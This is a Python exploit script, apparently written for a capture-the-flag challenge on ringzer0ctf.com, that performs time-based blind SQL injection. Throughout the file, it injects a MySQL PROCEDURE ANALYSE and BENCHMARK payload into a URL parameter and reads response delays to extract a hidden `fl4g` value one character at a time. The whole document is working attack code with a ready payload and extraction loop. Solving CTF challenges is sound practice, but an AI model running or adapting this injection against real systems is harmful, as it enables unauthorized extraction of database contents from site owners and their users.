#!/usr/bin/env python3
import string
import time
from urllib.parse import quote

import requests


BASE = "http://challenges.ringzer0ctf.com:10189/clients.php?max="
BENCH = 12000000
PREFIX = "1,1 PROCEDURE analyse((select extractvalue(rand(),concat(0x3a,(IF("
SUFFIX = f",BENCHMARK({BENCH},SHA1(1)),1))))),1)"


class Oracle:
    def __init__(self):
        self.s = requests.Session()
        self.s.headers["User-Agent"] = "codex-ctf-fl4g-value"
        self.threshold = 3.0

    def once(self, cond):
        url = BASE + quote(PREFIX + cond + SUFFIX, safe="")
        start = time.time()
        try:
            self.s.get(url, timeout=35)
            return time.time() - start
        except requests.RequestException as exc:
            print(f"[!] {exc}")
            time.sleep(1)
            return None

    def check(self, cond):
        t1 = self.once(cond)
        if t1 is None:
            t1 = self.once(cond)
        if t1 is None:
            return False
        if t1 <= self.threshold:
            print(f"[F] {cond} -> {t1:.2f}")
            return False
        t2 = self.once(cond)
        ok = t2 is not None and t2 > self.threshold
        print(f"[{'T' if ok else 'f?'}] {cond} -> {t1:.2f}, {t2 if t2 is not None else None}")
        return ok


def hx(s):
    return "0x" + s.encode().hex()


def extract(o, expr, alphabet, max_len):
    out = ""
    for pos in range(1, max_len + 1):
        # Verify end-of-string twice because a false negative only costs more extraction.
        if o.check(f"LENGTH(({expr}))<{pos}") and o.check(f"LENGTH(({expr}))<{pos}"):
            return out
        for ch in alphabet:
            if o.check(f"SUBSTR(({expr}),{pos},1)={hx(ch)}"):
                out += ch
                print(f"[+] pos={pos} ch={ch!r} out={out!r}", flush=True)
                break
        else:
            raise RuntimeError(f"missed char {pos}; out={out!r}")
        if out.startswith("FLAG-") and len(out) >= 10 and out[-1] not in string.ascii_letters + string.digits + "-_":
            return out
    return out


def main():
    o = Oracle()
    print("sanity true", o.check("1=1"))
    print("sanity false", o.check("1=2"))
    expr = "SELECT `fl4g` FROM `flag` LIMIT 0,1"
    print("has value", o.check(f"LENGTH(({expr}))>0"))
    alphabet = "FLAG-" + string.ascii_letters + string.digits + "{}_@$.:/,-"
    seen = set()
    alphabet = "".join(c for c in alphabet if not (c in seen or seen.add(c)))
    value = extract(o, expr, alphabet, 96)
    print(f"[+] CANDIDATE={value}")


if __name__ == "__main__":
    main()
